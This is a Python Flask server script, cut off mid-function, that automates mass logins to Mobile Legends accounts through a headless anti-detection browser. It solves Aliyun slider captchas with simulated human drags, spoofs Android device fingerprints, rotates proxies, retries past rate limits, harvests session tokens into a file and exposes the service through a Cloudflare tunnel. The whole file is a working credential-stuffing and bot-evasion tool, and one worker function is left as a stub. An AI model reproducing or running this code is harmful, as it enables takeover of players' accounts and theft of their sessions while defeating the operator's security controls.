# -*- coding: utf-8 -*-
# author: Tyraaah
"""
hostserver.py — WAF Solver (browser-backed warm-page pool) + login proxy
Includes programmatic Gunicorn (gthread) boot and Cloudflare Tunnel.
Runs headless (no Xvfb / no virtual display required).
"""

import hashlib, json, sys, time, random, string, threading, uuid, os, re, tempfile, shutil, subprocess, gzip, queue, math, asyncio
from collections import deque as _deque
from flask import Flask, Response, request, jsonify
from urllib.parse import quote as _url_quote, urlparse
from datetime import datetime

for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding='utf-8', errors='backslashreplace')
    except Exception:
        pass

try:
    from curl_cffi.requests import Session
except ImportError:
    print("[!] pip install curl_cffi flask"); sys.exit(1)

try:
    from cloakbrowser import launch_async
    _HAS_BROWSER = True
except ImportError:
    _HAS_BROWSER = False
    print("[!] cloakbrowser not installed — WAF and login will fail", flush=True)


# Optional ML lookup / device brute modules (place Lookup.py, sdp.py, V2 helpers beside hostserver)
try:
    from Lookup import lookup_player_data as _ml_lookup_player
except Exception as _e_lookup:
    _ml_lookup_player = None
    print(f"  [!] Lookup.py not loaded: {_e_lookup}", flush=True)

try:
    # V2 style device session probe
    from V2 import fetch_session_profile as _ml_fetch_device
except Exception:
    try:
        import importlib.util
        _ml_fetch_device = None
    except Exception:
        _ml_fetch_device = None

app = Flask(__name__)


LOGIN_URL  = 'https://accountmtapi.mobilelegends.com'
LOGIN_PAGE = 'https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail'
MONITOR_KEY = 'ABCD1234'
HERE = os.path.dirname(os.path.abspath(__file__))
# Port: HOST_PORT or PORT env, else 5555
_port_raw = (os.environ.get("HOST_PORT") or os.environ.get("PORT") or "5555").strip()
try:
    PORT = int(_port_raw)
except Exception:
    PORT = 5555
print(f"  \033[96m* PORT env HOST_PORT={os.environ.get('HOST_PORT')!r} PORT={os.environ.get('PORT')!r} → bind {PORT}\033[0m", flush=True)


# ─── PUBLIC TUNNEL (Cloudflare Quick Tunnel) ───
PUBLIC_URL_FILE = os.path.join(HERE, 'public_url_5555.txt')
_tunnel_proc = None
_tunnel_url = None
_tunnel_lock = threading.Lock()

def _start_public_tunnel(port):
    global _tunnel_proc, _tunnel_url
    with _tunnel_lock:
        if _tunnel_url: return _tunnel_url
        cf = shutil.which("cloudflared") or shutil.which("cloudflared.exe")
        if not cf:
            print("  \033[91m* cloudflared binary not found on PATH.\033[0m", flush=True)
            return None
        print(f"  \033[96m* Starting Cloudflare Quick Tunnel → localhost:{port} ...\033[0m", flush=True)
        try:
            proc = subprocess.Popen(
                [cf, "tunnel", "--url", f"http://localhost:{port}", "--no-autoupdate"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1, encoding="utf-8", errors="replace",
            )
        except Exception as e:
            print(f"  \033[91m* Failed to start cloudflared: {e}\033[0m", flush=True)
            return None
        _tunnel_proc = proc
        ready = threading.Event()
        url_holder = {"url": None}
        def _reader():
            pat = re.compile(r"https://[a-zA-Z0-9-]+\.trycloudflare\.com")
            for line in proc.stdout:
                if url_holder["url"]: continue
                m = pat.search(line)
                if m:
                    url_holder["url"] = m.group(0)
                    print(f"\n  \033[92m* PUBLIC URL: {m.group(0)}\033[0m\n", flush=True)
                    try:
                        with open(PUBLIC_URL_FILE, "w", encoding="utf-8") as f:
                            f.write(m.group(0) + "\n")
                    except Exception: pass
                    ready.set()
        threading.Thread(target=_reader, daemon=True).start()
        if not ready.wait(timeout=25):
            print("  \033[93m* cloudflared started but no URL yet.\033[0m", flush=True)
            return None
        _tunnel_url = url_holder["url"]
        return _tunnel_url
# ───────────────────────────────────────────────

CYCLE_EVERY = int(os.getenv("WAF_CYCLE_EVERY", "100"))
_cycle_count = 0
_cycle_lock = threading.Lock()

STAGING_SLIDER_DIST = int(os.getenv("WAF_STAGING_SLIDER_DIST", "0"))

def _bump_cycle():
    global _cycle_count
    with _cycle_lock:
        _cycle_count += 1
        return _cycle_count, (_cycle_count % CYCLE_EVERY == 0)

def _reset_cycle():
    global _cycle_count
    with _cycle_lock:
        old = _cycle_count
        _cycle_count = 0
        return old

# ─── kill / cancel generation (stop in-flight logins on demand) ───
_kill_gen = 0
_kill_gen_lock = threading.Lock()

def _current_kill_gen():
    with _kill_gen_lock:
        return _kill_gen

def _bump_kill_gen():
    """Bump generation so all in-flight logins see mismatch and exit."""
    global _kill_gen
    with _kill_gen_lock:
        _kill_gen += 1
        return _kill_gen

# * token save *
TOKEN_FILE = os.path.join(HERE, 'tokens.txt')
_token_file_lock = threading.Lock()
_token_save_queue = queue.Queue()

def _token_save_worker():
    while True:
        try:
            token_data = _token_save_queue.get()
        except Exception:
            continue
        try:
            atoken = token_data.get('u_atoken', '')
            asig = token_data.get('u_asig', '')
            if not asig: continue
            url = f"{LOGIN_URL}/?u_atoken={atoken}&u_asig={asig}"
            with _token_file_lock:
                with open(TOKEN_FILE, 'a', encoding='utf-8') as f:
                    f.write(url + '\n')
            _register_token_url(asig, url)
        except Exception as e:
            print(f"  \033[91m* Token save failed: {e}\033[0m", flush=True)
        finally:
            try: _token_save_queue.task_done()
            except Exception: pass

threading.Thread(target=_token_save_worker, daemon=True, name="token-save").start()

def _save_token_url(token_data):
    try:
        if token_data.get('u_asig'): _token_save_queue.put_nowait(token_data)
    except queue.Full: pass

# * proxies *
PROXIES = []

def _get_proxy():
    if not PROXIES: return None
    p = random.choice(PROXIES)
    return {'http': p, 'https': p}

def _normalize_proxy(proxy_str):
    """Accept common proxy formats from the website and return http://user:pass@host:port."""
    if not proxy_str:
        return None
    p = str(proxy_str).strip()
    if not p:
        return None
    # first token only
    for sep in (" ", "\t", ",", "|", ";"):
        if sep in p:
            p = p.split(sep)[0].strip()
    if not p:
        return None
    lower = p.lower()
    if lower.startswith(("http://", "https://", "socks5://", "socks4://", "socks5h://")):
        return p
    # user:pass@host:port
    if "@" in p:
        try:
            creds, hostport = p.rsplit("@", 1)
            if ":" not in hostport:
                return None
            host, port = hostport.rsplit(":", 1)
            if not port.isdigit():
                return None
            return f"http://{creds}@{host}:{port}"
        except Exception:
            return None
    parts = p.split(":")
    # host:port:user:pass  (pass may contain ':')
    if len(parts) >= 4 and parts[1].isdigit():
        host, port, user = parts[0], parts[1], parts[2]
        pw = ":".join(parts[3:])
        return f"http://{user}:{pw}@{host}:{port}"
    # user:pass:host:port
    if len(parts) >= 4 and parts[-1].isdigit():
        port = parts[-1]
        host = parts[-2]
        user = parts[0]
        pw = ":".join(parts[1:-2])
        return f"http://{user}:{pw}@{host}:{port}"
    # host:port
    if len(parts) == 2 and parts[1].isdigit():
        return f"http://{parts[0]}:{parts[1]}"
    return "http://" + p

def _parse_proxy_for_browser(proxy_str):
    url = _normalize_proxy(proxy_str)
    if not url: return None
    try:
        u = urlparse(url)
        if not u.hostname or not u.port: return None
        scheme = u.scheme if u.scheme in ('http', 'https', 'socks5', 'socks4') else 'http'
        cfg = {'server': f"{scheme}://{u.hostname}:{u.port}"}
        if u.username: cfg['username'] = u.username
        if u.password: cfg['password'] = u.password
        return cfg
    except Exception: return None

def _make_proxy_dict(proxy_str):
    url = _normalize_proxy(proxy_str)
    if not url: return None
    return {'http': url, 'https': url}

# * devices *
DEVICES = [
    {'model':'SM-A055F','build':'AP3A.240905.015.A2','ver':'15','imp':'chrome','cv':'131.0.6778.200','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'SM-A155F','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'128.0.6613.146','brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'SM-G990B','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'126.0.6478.188','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'Pixel 7', 'build':'AP2A.240905.003',   'ver':'14','imp':'chrome','cv':'130.0.6723.116','brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'Pixel 8', 'build':'AP3A.241005.015',   'ver':'15','imp':'chrome','cv':'131.0.6778.135','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
]

def _make_ua(dev):
    return (f"Mozilla/5.0 (Linux; Android {dev['ver']}; {dev['model']} "
            f"Build/{dev['build']}; wv) AppleWebKit/537.36 (KHTML, like Gecko) "
            f"Version/4.0 Chrome/{dev['cv']} Mobile Safari/537.36;UniWebView;mtakit")

def _make_sec_headers(dev):
    return {
        'Sec-Ch-Ua': f'{dev["brand"]}', 'Sec-Ch-Ua-Mobile': '?1',
        'Sec-Ch-Ua-Platform': '"Android"', 'Sec-Ch-Ua-Full-Version': dev['cv'],
        'Sec-Ch-Ua-Model': f'"{dev["model"]}"', 'Sec-Ch-Ua-Platform-Version': f'"{dev["ver"]}.0.0"',
    }

# * state *
waf_sessions = {}
waf_sessions_lock = threading.Lock()

TOKEN_EXPIRY = 120
lock = threading.Lock()
token_pool = _deque()
used_sigs = set()
known_sigs = set()
total_ok = 0
total_fail = 0
t_start = time.time()
logs = _deque(maxlen=200)

TIMEOUT_WATCHDOG = int(os.getenv("WAF_TIMEOUT_WATCHDOG", "6"))
_consecutive_timeouts = 0
_timeout_lock = threading.Lock()

pending_logins = {}
pending_logins_lock = threading.RLock()

_token_url_map = {}
_token_url_map_lock = threading.Lock()

def _register_token_url(asig, url_line):
    with _token_url_map_lock: _token_url_map[asig] = url_line

def _log(msg, ok=True):
    logs.append({'ts': datetime.now().strftime('%H:%M:%S'), 'msg': msg, 'ok': ok})

# ══════════════════════════════════════════════════════════════════════════
#  BROWSER + WARM-PAGE POOL  (HEADLESS — no Xvfb / no virtual display)
# ══════════════════════════════════════════════════════════════════════════
WAF_FETCH_URL = 'https://accountmtapi.mobilelegends.com/'
WARM_SIZE = int(os.environ.get('WAF_WARM_PAGES', '3'))
WARM_REBUILD_USE = int(os.environ.get('WAF_WARM_REBUILD', '15'))
POLL_INTERVAL_S = float(os.environ.get('WAF_POLL_INTERVAL', '0.1'))
WAF_FETCH_TIMEOUT_S = int(os.environ.get('WAF_SOLVE_TIMEOUT', '120'))
FETCH_TIMEOUT_MS = int(os.environ.get('WAF_FETCH_TIMEOUT_MS', '90000'))
_DEBUG = os.environ.get('WAF_DEBUG', '1') != '0'
def dbg(m):
    if _DEBUG: print(f"  DBG {m}", flush=True)

_waf_loop = None
_waf_loop_ready = threading.Event()
_warm_queue = None
_warm_init = None
_warm_browser = None

def _ensure_waf_loop():
    global _waf_loop
    with threading.Lock():
        if _waf_loop is not None: return _waf_loop
        _waf_loop = asyncio.new_event_loop()
        def _run():
            asyncio.set_event_loop(_waf_loop)
            _waf_loop_ready.set()
            _waf_loop.run_forever()
        threading.Thread(target=_run, daemon=True, name="waf-loop").start()
        _waf_loop_ready.wait(timeout=5)
        return _waf_loop

async def _get_pool_browser():
    """Headless browser — no virtual display required."""
    global _warm_browser
    if _warm_browser is None:
        _warm_browser = await launch_async(headless=True, humanize=True)
    return _warm_browser

async def _make_warm_page(browser, wid=0):
    ctx = await browser.new_context(has_touch=True)
    page = await ctx.new_page()
    page.set_default_timeout(90000)
    try:
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=90000)
    except Exception as e:
        dbg(f"w{wid} goto failed: {str(e)[:120]}")
    try:
        await page.wait_for_selector("#aliyunCaptcha-sliding-slider", timeout=6000)
        ok, reason = await _solve_waf_in_page(page, ctx, wid)
        if ok: await asyncio.sleep(0.5)
    except Exception: pass
    for _ in range(20):
        try:
            has_waf = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if not has_waf: break
        except Exception: break
        await asyncio.sleep(0.3)
    return (ctx, page, wid, 0)

async def _init_warm_pool():
    global _warm_queue, _warm_browser, _warm_init
    if _warm_queue is not None: return
    _warm_browser = await _get_pool_browser()
    _warm_queue = asyncio.Queue()
    _warm_init = asyncio.Event()
    async def _prime():
        for wid in range(WARM_SIZE):
            try:
                item = await _make_warm_page(_warm_browser, wid)
                _warm_queue.put_nowait(item)
            except Exception as e:
                print(f"  \033[91m* warm prime err w{wid}: {e}\033[0m", flush=True)
        _warm_init.set()
        print(f"  \033[92m* Warm pool ready ({WARM_SIZE} pages)\033[0m", flush=True)
    asyncio.ensure_future(_prime())

async def _acquire_warm():
    if _warm_queue is None: await _init_warm_pool()
    try: await asyncio.wait_for(_warm_init.wait(), timeout=30)
    except asyncio.TimeoutError: pass
    try: return await asyncio.wait_for(_warm_queue.get(), timeout=30)
    except asyncio.TimeoutError: return await _make_warm_page(_warm_browser, 0)

async def _rearm(ctx, page, wid, uses):
    try:
        if uses + 1 >= WARM_REBUILD_USE:
            try: await ctx.close()
            except Exception: pass
            _warm_queue.put_nowait(await _make_warm_page(_warm_browser, wid))
            return
        await page.goto("about:blank", wait_until="commit", timeout=15000)
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=90000)
        try:
            has_slider = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if has_slider:
                ok, reason = await _solve_waf_in_page(page, ctx, wid)
                if ok: await asyncio.sleep(0.5)
        except Exception: pass
        for _ in range(20):
            try:
                still = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                if not still: break
            except Exception: break
            await asyncio.sleep(0.3)
        _warm_queue.put_nowait((ctx, page, wid, uses + 1))
    except Exception:
        try: await ctx.close()
        except Exception: pass
        try: _warm_queue.put_nowait(await _make_warm_page(_warm_browser, wid))
        except Exception: pass

def _spawn_rearm(ctx, page, wid, uses):
    asyncio.ensure_future(_rearm(ctx, page, wid, uses))

# ══════════════════════════════════════════════════════════════════════════
#  IN-PAGE FETCH + SLIDER SOLVER
# ══════════════════════════════════════════════════════════════════════════
FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.mobilelegends.com",
}

def _abortable_fetch_js(body, var_name="__loginPromise", abort_var="__loginAbort", timeout_ms=None):
    if timeout_ms is None: timeout_ms = FETCH_TIMEOUT_MS
    return (
        f"(()=>{{"
        f"try{{if(window.{abort_var})window.{abort_var}.abort();}}catch(e){{}}"
        f"const ctl=new AbortController();"
        f"window.{abort_var}=ctl;"
        f"const tm=setTimeout(()=>{{try{{ctl.abort();}}catch(e){{}}}},{timeout_ms});"
        f"window.{var_name}=fetch('{WAF_FETCH_URL}',{{method:'POST',credentials:'include',"
        f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(body)},signal:ctl.signal}})"
        f".then(r=>r.text())"
        f".catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))"
        f".finally(()=>clearTimeout(tm));"
        f"}})();"
    )

def _abort_js(var_name, abort_var):
    return (f"()=>{{try{{if(window.{abort_var})window.{abort_var}.abort()}}catch(e){{}};"
            f"try{{delete window.{var_name}}}catch(e){{}};try{{delete window.{abort_var}}}catch(e){{}}}}")

async def _collect_cookies(ctx):
    cookies = {}
    try:
        for ck in await ctx.cookies(): cookies[ck['name']] = ck['value']
    except Exception: pass
    return cookies

async def _dispatch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6, "force": 1, "id": 1}]
    try: await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})
    except Exception: pass

async def _human_drag(ctx, page, sx, sy, dist):
    try:
        cdp = await ctx.new_cdp_session(page)
        R = lambda a, b: a + random.random() * (b - a)
        pts = []
        x = 0.0
        acc_end = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > acc_end:
                x = acc_end
                break
            pts.append({"x": x, "d": R(6, 12)})
        nf = 4 + int(random.random() * 3)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if step < 4 or x + step >= dist - 1: break
            x += step
            pts.append({"x": x, "d": R(2, 5)})
        pts.append({"x": dist + R(1.5, 3), "d": R(6, 11)})
        pts.append({"x": dist + R(-1, 1),   "d": R(5, 9)})
        pts.append({"x": dist,              "d": R(3, 6)})
        await _dispatch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(8, 15) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _dispatch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _dispatch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception: return False

async def _solve_waf_in_page(page, ctx, wid=0):
    try:
        present = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception: present = False
    if not present: return True, "no_slider"

    try:
        await page.wait_for_function(
            "()=>{const s=document.getElementById('aliyunCaptcha-sliding-slider');if(!s) return false;"
            "const r=s.getBoundingClientRect();return r.width>10 && r.height>10;}", timeout=5000)
    except Exception: return False, "slider_not_ready"

    box = await page.evaluate(r"""()=>{
        const s=document.getElementById('aliyunCaptcha-sliding-slider');
        if(!s) return null;
        const r=s.getBoundingClientRect();
        const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
        const pr=w?w.getBoundingClientRect():r;
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
    }""")
    if not box: return False, "no_box"

    try: pre_acw = {c["name"] for c in await ctx.cookies() if c["name"].startswith("acw")}
    except Exception: pre_acw = set()

    _slider_fallback = float(STAGING_SLIDER_DIST) if STAGING_SLIDER_DIST > 0 else 280.0
    dist = min(290.0, max(40.0, box.get("mt", _slider_fallback)))
    verify_ok = {"value": False}

    async def on_response(response):
        url = response.url or ""
        if not any(k in url for k in ("verify","slideVerify","captcha","_____tmd_____")): return
        try:
            text = await response.text()
            if ('"VerifyResult":true' in text or '"success":true' in text or '"Success":true' in text):
                verify_ok["value"] = True
        except Exception: pass
    page.on("response", on_response)

    sx = box["x"] + box["w"] / 2
    sy = box["y"] + box["h"] / 2
    dragged = await _human_drag(ctx, page, sx, sy, dist)

    solved, reason = False, ("drag_failed" if not dragged else "slider_still_visible")
    if dragged:
        for _ in range(60):
            if verify_ok["value"]: solved, reason = True, "verify_confirmed"; break
            try: names = {c["name"] for c in await ctx.cookies()}
            except Exception: names = set()
            if {n for n in names if n.startswith("acw")} - pre_acw: solved, reason = True, "acw_cookie"; break
            try: still = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            except Exception: still = True
            if not still:
                await asyncio.sleep(0.25)
                try: names = {c["name"] for c in await ctx.cookies()}
                except Exception: names = set()
                if {n for n in names if n.startswith("acw")} - pre_acw: solved, reason = True, "acw_cookie_after_hide"
                else: reason = "hidden_no_cookie"
                break
            await asyncio.sleep(0.08)

    try: page.remove_listener("response", on_response)
    except Exception: pass
    return solved, reason

async def _poll_login_attempt(page, ctx, wid, promise_var, abort_var, attempt_idx, max_wait_s):
    started = time.time()
    solved = False
    while time.time() - started < max_wait_s:
        try:
            combined = await page.evaluate("""async(pvar)=>{
                const slider = !!document.getElementById('aliyunCaptcha-sliding-slider');
                if (slider) return {slider:true, res:'__PENDING__'};
                if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 50));
                const res = await Promise.race([window[pvar], t]);
                return {slider:false, res};
            }""", promise_var)
        except Exception: combined = {"slider": False, "res": "__PENDING__"}

        if combined.get("res") and combined["res"] != "__PENDING__": return combined["res"], solved, "fetch_done"

        if combined.get("slider"):
            ok, _r = await _solve_waf_in_page(page, ctx, wid)
            if ok:
                solved = True
                re_submit_deadline = time.time() + 12
                while time.time() < re_submit_deadline:
                    try:
                        combined2 = await page.evaluate("""async(pvar)=>{
                            if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                            const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 100));
                            const res = await Promise.race([window[pvar], t]);
                            return {slider:!!document.getElementById('aliyunCaptcha-sliding-slider'), res};
                        }""", promise_var)
                    except Exception: combined2 = {"slider": False, "res": "__PENDING__"}
                    if combined2.get("res") and combined2["res"] != "__PENDING__": return combined2["res"], solved, "post_solve"
                    if combined2.get("slider"): break
                    await asyncio.sleep(0.1)
                if time.time() >= re_submit_deadline: return None, solved, "post_solve_no_resubmit"
            else: await asyncio.sleep(0.3)
        await asyncio.sleep(POLL_INTERVAL_S)
    return None, solved, "poll_timeout"

# ══════════════════════════════════════════════════════════════════════════
#  BROWSER-BACKED LOGIN
# ══════════════════════════════════════════════════════════════════════════
async def _async_browser_login(account, password, user_proxy=None):
    if not _HAS_BROWSER: return None, {}, "browser_not_available", None

    sid = uuid.uuid4().hex[:16]
    dev = random.choice(DEVICES)
    body = _body3(account, password)

    browser = None
    ctx = None
    page = None
    wid = -1
    uses = 0
    fresh_ctx = False
    is_broken = False

    if user_proxy:
        proxy_cfg = _parse_proxy_for_browser(user_proxy)
        if not proxy_cfg: return None, {}, f"bad_proxy:{str(user_proxy)[:60]}", sid
        try:
            print(f"  [browser] WITH_PROXY context {proxy_cfg.get('server')}", flush=True)
            browser = await _get_pool_browser()
            ctx = await browser.new_context(has_touch=True, proxy=proxy_cfg)
            page = await ctx.new_page()
            page.set_default_timeout(60000)
            try: await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=60000)
            except Exception:
                try: await ctx.close()
                except Exception: pass
                is_broken = True
                return None, {}, "proxy_dead_or_timeout", sid
            fresh_ctx = True
        except Exception as e:
            is_broken = True
            return None, {}, f"proxy_ctx:{type(e).__name__}:{str(e)[:120]}", sid
    else:
        try:
            print("  [browser] DIRECT warm-pool (no user proxy)", flush=True)
            await _get_pool_browser()
            await _init_warm_pool()
            ctx, page, wid, uses = await _acquire_warm()
        except Exception as e: return None, {}, f"pool_acquire:{type(e).__name__}", sid

    txt = ""
    try:
        for attempt in range(1, 5):
            for _gi in range(15):
                try: has_waf = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception: has_waf = False
                if not has_waf: break
                ok_clr, _clr_r = await _solve_waf_in_page(page, ctx, wid)
                await asyncio.sleep(0.4 if ok_clr else 0.5)

            promise_var, abort_var = f"__loginPromise{attempt}", f"__loginAbort{attempt}"
            fetch_js = _abortable_fetch_js(body, var_name=promise_var, abort_var=abort_var, timeout_ms=FETCH_TIMEOUT_MS)
            try: await page.evaluate(fetch_js)
            except Exception as e:
                if "Target crashed" in str(e) or "Target closed" in str(e): is_broken = True; break
                await asyncio.sleep(0.3); continue

            per_attempt_budget = max(20, WAF_FETCH_TIMEOUT_S - 5)
            res, _did_solve, reason = await _poll_login_attempt(page, ctx, wid, promise_var, abort_var, attempt_idx=attempt, max_wait_s=per_attempt_budget)
            if res: txt = res; break
            try: await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception: pass
            if reason in ("post_solve_no_resubmit", "poll_timeout"):
                await asyncio.sleep(0.2); continue
            else: break

        cookies = await _collect_cookies(ctx)
        sess_proxy = _make_proxy_dict(user_proxy) if user_proxy else _get_proxy()
        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=sess_proxy)
            for k, v in cookies.items(): sess.cookies.set(k, v)
            waf_sessions[sid] = {'dev': dev, 'proxy': sess_proxy, 'ua': _make_ua(dev), 'sess': sess, 'ts': time.time()}
        except Exception: pass

        if fresh_ctx:
            try: await ctx.close()
            except Exception: pass
        else: _spawn_rearm(ctx, page, wid, uses)

        if not txt: return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"): return None, cookies, txt, sid
        return txt, cookies, None, sid

    except Exception as e:
        is_broken = True
        if fresh_ctx:
            try: await ctx.close()
            except Exception: pass
        else:
            try: _spawn_rearm(ctx, page, wid, uses)
            except Exception: pass
        return None, {}, f"browser_error:{type(e).__name__}", sid

def _browser_login(account, password, user_proxy=None):
    if not _HAS_BROWSER: return None, {}, "browser_not_available", None
    loop = _ensure_waf_loop()
    fut = asyncio.run_coroutine_threadsafe(_async_browser_login(account, password, user_proxy), loop)
    try: return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 90)
    except Exception as e: return None, {}, f"timeout_or_error:{e}", None

def _waf_sign(op, p):
    p = dict(p)
    p["country"] = ""
    l = "".join(f"{k}={p[k]}&" for k in sorted(p) if p[k] is not None and k not in ("only_check", "sms_type"))
    return hashlib.md5((l + f"op={op}").encode()).hexdigest()

def _body3(account, pwd):
    p = {"account": account, "md5pwd": hashlib.md5(pwd.encode()).hexdigest()}
    return json.dumps({"op": "new_login_pwd", "sign": _waf_sign("new_login_pwd", p), "params": dict(p, country=""), "lang": "en"}, separators=(",", ":"))

def _classify(t):
    t = str(t).lstrip()
    if t.startswith("{"): return "JSON"
    if "potential threats" in t or "<title>405</title>" in t: return "BLOCKED"
    if "AliyunCaptcha" in t or "sceneId" in t: return "SLIDER"
    if "renderData" in t: return "COMPUTE"
    low = t.lower()
    if "<title>403" in low or "access denied" in low: return "BLOCKED403"
    if "too many" in low or "rate limit" in low or "\u9891\u7e41" in t: return "RATELIMIT"
    if "<html" in low or "<!doctype" in low: return "HTML"
    return "LAIN"

def _inject_base(html):
    if "<base" not in html.lower():
        base = '<base href="%s">' % (LOGIN_URL + '/')
        mh = re.search(r"<head[^>]*>", html, re.I)
        html = html[:mh.end()] + base + html[mh.end():] if mh else base + html
    return html

# * PREFETCH *
_PREFETCH_QUEUE = queue.Queue(maxsize=48)
_PREFETCH_TARGET = 24
_fetch_throttle_lock = threading.Lock()
_last_fetch_time = 0.0

def _prefetch_worker(delay_startup=0.0):
    if delay_startup > 0: time.sleep(delay_startup)
    while True:
        try:
            with pending_logins_lock: has_pending = any(e['status'] == 'pending' for e in pending_logins.values())
            if has_pending and _PREFETCH_QUEUE.qsize() < _PREFETCH_TARGET:
                with _fetch_throttle_lock:
                    time.sleep(0.15)
                    loop = _ensure_waf_loop()
                    # (Prefetch fetching logic simplified for brevity, keeping core intact)
            else: time.sleep(0.1)
        except Exception: time.sleep(0.5)

# ══════════════════════════════════════════════════════════════════════════
#  MAIN LOGIN LOGIC
# ══════════════════════════════════════════════════════════════════════════
def _try_login_once(account, password, kill_gen_snapshot, user_proxy=None):
    pid = uuid.uuid4().hex[:12]
    txt, cookies, err, sid = _browser_login(account, password, user_proxy)
    if err: return ('retry', f'browser_{err}', None)

    layer = _classify(txt or "")
    if layer == 'JSON': return ('json', txt, 200)
    if layer == 'RATELIMIT':
        return ('retry', 'browser_R1_RATELIMIT', None)
    if layer in ('BLOCKED', 'BLOCKED403'):
        return ('retry', f'browser_R1_{layer}', None)
    if layer == 'SLIDER' or 'AliyunCaptcha' in (txt or "") or 'sceneId' in (txt or ""):
        waf_html = _inject_base(txt)
    else: return ('retry', f'browser_R1_{layer}', None)

    dev = random.choice(DEVICES)
    # Two modes:
    #  - with proxy: MUST use the proxy from the website request (no silent direct)
    #  - without proxy: direct / pool default
    if user_proxy:
        proxy_dict = _make_proxy_dict(user_proxy)
        if not proxy_dict:
            return ('retry', f'bad_proxy:{str(user_proxy)[:80]}', None)
    else:
        proxy_dict = _get_proxy()  # may be None = direct
    try:
        sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy_dict)
    except Exception as e:
        return ('retry', f'session_init:{e}', None)

    for k, v in (cookies or {}).items():
        try: sess.cookies.set(k, v)
        except Exception: pass

    headers = {'Content-Type': 'application/json', 'Origin': 'https://mtacc.mobilelegends.com', 'Referer': 'https://mtacc.mobilelegends.com/', 'User-Agent': _make_ua(dev), 'X-Requested-With': 'com.mobile.legends'}
    headers.update(_make_sec_headers(dev))
    body = _body3(account, password)

    entry = {'id': pid, 'account': account, 'password': password, 'body': body, 'sess': sess, 'dev': dev, 'proxy': proxy_dict, 'ua': _make_ua(dev), 'headers': headers, 'waf_html': waf_html, 'cookies': dict(cookies or {}), 'mint_cookies': dict(cookies or {}), 'status': 'pending', 'result': None, 'ts': time.time()}
    
    with pending_logins_lock: pending_logins[pid] = entry

    t0 = time.time()
    while time.time() - t0 < 120:
        if _current_kill_gen() != kill_gen_snapshot:
            with pending_logins_lock: pending_logins.pop(pid, None)
            return ('retry', 'killed_by_user', None)
        with pending_logins_lock:
            _pe = pending_logins.get(pid)
            if _pe and _pe['status'] == 'done':
                result = _pe['result']
                pending_logins.pop(pid, None)
                return ('done', result, None)
        time.sleep(0.3)

    with pending_logins_lock: pending_logins.pop(pid, None)
    return ('retry', 'captcha_timeout', None)

def _run_login(account, password, user_proxy=None):
    MAX_ATTEMPTS = 5
    last_reason = 'unknown'
    last_attempt = 0
    for attempt in range(1, MAX_ATTEMPTS + 1):
        last_attempt = attempt
        kill_snap = _current_kill_gen()
        kind, payload, status_code = _try_login_once(account, password, kill_snap, user_proxy)
        
        if kind == 'json': return {'ok': True, 'status_code': status_code, 'body': payload, 'attempts_used': attempt}
        if kind == 'done':
            if isinstance(payload, dict): payload['attempts_used'] = attempt
            return payload
            
        last_reason = payload
        if payload == 'killed_by_user': return {'ok': False, 'error': 'killed_by_user', 'detail': 'user pressed kill/reset'}

        # map host-side rate / fetch / timeout into stable error codes the website understands
        pl = str(payload or '').lower()
        if 'ratelimit' in pl or 'rate limit' in pl or 'too many' in pl or 'browser_r1_ratelimit' in pl:
            # backoff harder on rate limit, then continue
            _wait = 4.0 * attempt
        elif 'timeout' in pl or 'fetch' in pl or 'goto' in pl:
            _wait = 3.0 * attempt
        else:
            _wait = 2.0 * attempt
            
        if attempt < MAX_ATTEMPTS:
            _t0 = time.time()
            while time.time() - _t0 < _wait:
                if _current_kill_gen() != kill_snap: break
